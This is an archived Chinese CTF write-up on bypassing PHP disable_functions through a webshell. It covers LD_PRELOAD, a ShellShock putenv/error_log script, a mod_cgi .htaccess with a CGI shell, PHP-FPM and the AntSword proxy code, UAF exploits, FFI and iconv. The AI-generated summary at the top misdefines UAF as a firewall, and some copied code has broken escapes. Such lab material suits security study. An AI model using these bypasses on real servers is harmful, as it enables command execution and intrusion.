---
title: Bypass disable_function | s1rius' space
author: s1rius
blog_name: s1rius' space
blog_url: https://blog.s1rius.space/
source_url: https://blog.s1rius.space/2022/05/Bypass%20disable_function
published_at: '2025-11-03'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- s1rius
- sec
- ctf
- web
- technology
summary: Bypass disable_function
license: 版权归原作者所有
content_hash: sha256:8c98d76432a37d575813107d0a32c150ffcd46621bcb5a15200894abd895c3ad
---

> **原文标题**：Bypass disable_function | s1rius' space
> **作者 / 博客**：s1rius（[s1rius' space](https://blog.s1rius.space/)）
> **原文链接**：<https://blog.s1rius.space/2022/05/Bypass%20disable_function>
> **发布日期**：2025-11-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

S1riusのAI摘要

MiMo-2.6-Flash

这里是S1rius AI，这篇文章主要介绍了几种绕过PHP中禁用函数的方法。首先，通过LD_PRELOAD和蚁剑插件可以绕过`disable_function`；其次，ShellShock环境下环境变量处理不当会导致连接失败，需要调整环境变量；Apache Mod CGI模式下，攻击者可以绕过PHP限制执行系统命令，需确保mod_cgi启用并允许.htaccess文件写入；PHP-FPM模式下，可以通过蚁剑绕过；UAF（User-Application Firewall）漏洞利用包括GC、Json Serializer UAF、Backtrace UAF等，分别针对PHP垃圾回收堆溢出、JSON序列化堆溢出和debug_backtrace函数堆溢出；FFI（Foreign Function Interface）中，PHP禁用了多个函数，但可以通过蚁剑绕过；最后，iconv漏洞利用可以在GitHub上找到相关脚本。

Bypass disable_function

## LD_PRELOAD

时间紧 于是先采用最省时的方法
先蚁剑连

![在这里插入图片描述](./images/01.webp)

发现打不开 flag 文件
要使用蚁剑插件`绕过disabled function`

> 如果蚁剑插件市场打不开的话可以去 github 搜
> github 上有说明 按着他的安

连上之后在蚁剑主页面右键 webshell 使用该插件
按照步骤操作
成功后把 webshell 地址改为 http://……/.antproxy.php
在连上就能 tac 了
`tac /flag`

## ShellShock

进去发现连不上
查了下大佬博客说是环境不正常
原理如下

> 如果环境变量的值以字符() {开头，那么这个变量就会被当作是一个导入函数的定义（Export），这种定义只有在 shell 启动的时候才生效。

脚本

PHP

```php
<?php
$cmd = " tac /flag>/var/www/html/1.txt";
putenv("PHP_DMIND=() { :; };$cmd");
error_log("dmind",1);
echo file_get_contents("/var/www/html/1.txt");
?>
```

用蚁剑传进去后
浏览器访问这个文件即可在 1.txt 看到 flag

![在这里插入图片描述](./images/02.webp)

## Apache Mod CGI

![在这里插入图片描述](./images/03.webp)

如果.htaccess 文件被攻击者修改的话，攻击者就可以利用 apache 的 mod_cgi 模块，直接绕过 PHP 的任何限制，来执行系统命令

> 1.Mod CGI 就是把 PHP 做为 APACHE 一个内置模块，让 apache http 服务器本身能够支持 PHP 语言，不需要每一个请求都通过启动 PHP 解释器来解释 PHP. 2.它可以将 cgi-script 文件或者用户自定义标识头为 cgi-script 的文件通过服务器运行. 3.在.htaccess 文件中可定制用户定义标识头 4.添加 Options +ExecCGI，代表着允许使用 mod_cgi 模块执行 CGI 脚本 5.添加 AddHandler cgi-script .cgi，代表着包含.cgi 扩展名的文件都将被视为 CGI 程序

条件

1. 必须是 apache 环境
2. mod_cgi 已经启用
3. 必须允许.htaccess 文件，也就是说在 httpd.conf 中，要注意 AllowOverride 选项为 All，而不是 none
4. 必须有权限写.htaccess 文件

### 脚本：

.htaccess

Nginx

```nginx
Options +ExecCGI AddHandler cgi-script .cgi
```

shell.cgi

Shell

```shell
#!/bin/sh
echo&&cd "/var/www/html/backdoor";cat shell.cgi;echo 96642;pwd;echo c26b314f4b
```

### 简单方法：

蚁剑连
还是那个插件 bypass！

![在这里插入图片描述](./images/04.webp)

## PHP-FPM

1. FPM 是 fast-cgi 的协议解析器
2. webserver 使用 cgi 协议封装好用户的请求发送给 FPM
3. FPM 按照 cgi 的协议将 TCP 流解析成真正的数据

![在这里插入图片描述](./images/05.webp)

蚁剑 bypass
模式：FPM
地址：127.0.0.1：9000 或 localhost：9000
植入后修改 shell 地址为 http://……/.antproxy.php

PHP

```php
<?php
function get_client_header(){
    $headers=array();
    foreach($_SERVER as $k=>$v){
        if(strpos($k,'HTTP_')===0){
            $k=strtolower(preg_replace('/^HTTP/', '', $k));
            $k=preg_replace_callback('/_\w/','header_callback',$k);
            $k=preg_replace('/^_/','',$k);
            $k=str_replace('_','-',$k);
            if($k=='Host') continue;
            $headers[]="$k:$v";
        }
    }
    return $headers;
}
function header_callback($str){
    return strtoupper($str[0]);
}
function parseHeader($sResponse){
    list($headerstr,$sResponse)=explode("
",$sResponse, 2);
    $ret=array($headerstr,$sResponse);
    if(preg_match('/^HTTP/1.1 d{3}/', $sResponse)){
        $ret=parseHeader($sResponse);
    }
    return $ret;
}
set_time_limit(120);
$headers=get_client_header();
$host = "127.0.0.1";
$port = 61921;
$errno = '';
$errstr = '';
$timeout = 30;
$url = "/index.php";
if (!empty($_SERVER['QUERY_STRING'])){
    $url .= "?".$_SERVER['QUERY_STRING'];
};
$fp = fsockopen($host, $port, $errno, $errstr, $timeout);
if(!$fp){
    return false;
}
$method = "GET";
$post_data = "";
if($_SERVER['REQUEST_METHOD']=='POST') {
    $method = "POST";
    $post_data = file_get_contents('php://input');
}
$out = $method." ".$url." HTTP/1.1\r\n";
$out .= "Host: ".$host.":".$port."\r\n";
if (!empty($_SERVER['CONTENT_TYPE'])) {
    $out .= "Content-Type: ".$_SERVER['CONTENT_TYPE']."\r\n";
}
$out .= "Content-length:".strlen($post_data)."\r\n";
$out .= implode("\r\n",$headers);
$out .= "\r\n\r\n";
$out .= "".$post_data;
fputs($fp, $out);
$response = '';
while($row=fread($fp, 4096)){
    $response .= $row;
}
fclose($fp);
$pos = strpos($response, "\r\n\r\n");
$response = substr($response, $pos+4);
echo $response;
```

## UAF

### GC

> 利用的是 PHP Garbage Collector 程序中的堆溢出触发

[题目附件](https://bugs.php.net/bug.php?id=72530)
*其实蚁剑的 reference 就有这附件 包括后面的大佬脚本*
可以用蚁剑一把梭

![在这里插入图片描述](./images/06.webp)

另附
`[大佬poc](https://github.com/mm0r1/exploits)`
UAF 的脚本里面都有
`tql！`

### Json Serializer UAF

> 漏洞利用 json 在序列化中的堆溢出触发 bypass，漏洞为 bug #77843

蚁剑一把梭

### Backtrace UAF

> 漏洞利用的是 debug_backtrace 这个函数，可以利用该函数的漏洞返回已经销毁的变量的引用达成堆溢出，漏洞为 bug #76047

## FFI

[PHP FFI 详解](https://www.laruence.com/2020/03/11/5475.html)

> `**disabled function:**`
> pcntl_alarm,pcntl_fork,pcntl_waitpid,pcntl_wait,pcntl_wifexited,pcntl_wifstopped,pcntl_wifsignaled,pcntl_wifcontinued,pcntl_wexitstatus,pcntl_wtermsig,pcntl_wstopsig,pcntl_signal,pcntl_signal_get_handler,pcntl_signal_dispatch,pcntl_get_last_error,pcntl_strerror,pcntl_sigprocmask,pcntl_sigwaitinfo,pcntl_sigtimedwait,pcntl_exec,pcntl_getpriority,pcntl_setpriority,pcntl_async_signals,exec,shell_exec,popen,proc_open,passthru,symlink,link,syslog,imap_open,dl,mail,system,putenv

## iconv

- github.com/AntSwordProject/AntSword-Labs/tree/master/bypass_disable_functions/9/
- <https://gist.github.com/LoadLow/90b60bd5535d6c3927bb24d5f9955b80>

PHP

```php
<?php
function get_client_header(){
    $headers=array();
    foreach($_SERVER as $k=>$v){
        if(strpos($k,'HTTP_')===0){
            $k=strtolower(preg_replace('/^HTTP/', '', $k));
            $k=preg_replace_callback('/_\w/','header_callback',$k);
            $k=preg_replace('/^_/','',$k);
            $k=str_replace('_','-',$k);
            if($k=='Host') continue;
            $headers[]="$k:$v";
        }
    }
    return $headers;
}
function header_callback($str){
    return strtoupper($str[0]);
}
function parseHeader($sResponse){
    list($headerstr,$sResponse)=explode("
",$sResponse, 2);
    $ret=array($headerstr,$sResponse);
    if(preg_match('/^HTTP/1.1 d{3}/', $sResponse)){
        $ret=parseHeader($sResponse);
    }
    return $ret;
}
set_time_limit(120);
$headers=get_client_header();
$host = "127.0.0.1";
$port = 63947;
$errno = '';
$errstr = '';
$timeout = 30;
$url = "/index.php";
if (!empty($_SERVER['QUERY_STRING'])){
    $url .= "?".$_SERVER['QUERY_STRING'];
};
$fp = fsockopen($host, $port, $errno, $errstr, $timeout);
if(!$fp){
    return false;
}
$method = "GET";
$post_data = "";
if($_SERVER['REQUEST_METHOD']=='POST') {
    $method = "POST";
    $post_data = file_get_contents('php://input');
}
$out = $method." ".$url." HTTP/1.1\r\n";
$out .= "Host: ".$host.":".$port."\r\n";
if (!empty($_SERVER['CONTENT_TYPE'])) {
    $out .= "Content-Type: ".$_SERVER['CONTENT_TYPE']."\r\n";
}
$out .= "Content-length:".strlen($post_data)."\r\n";
$out .= implode("\r\n",$headers);
$out .= "\r\n\r\n";
$out .= "".$post_data;
fputs($fp, $out);
$response = '';
while($row=fread($fp, 4096)){
    $response .= $row;
}
fclose($fp);
$pos = strpos($response, "\r\n\r\n");
$response = substr($response, $pos+4);
echo $response;
```

[#web](/tags/web/) [#提权](/tags/%E6%8F%90%E6%9D%83/)

**文章作者：** [s1rius](https://blog.s1rius.space)

**本文链接：** <https://blog.s1rius.space/2022/05/Bypass%20disable_function/>

**版权声明：**
本博客所有文章除特别声明外，均采用
 [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)
许可协议，转载请注明出处！

打赏支持      复制文章链接
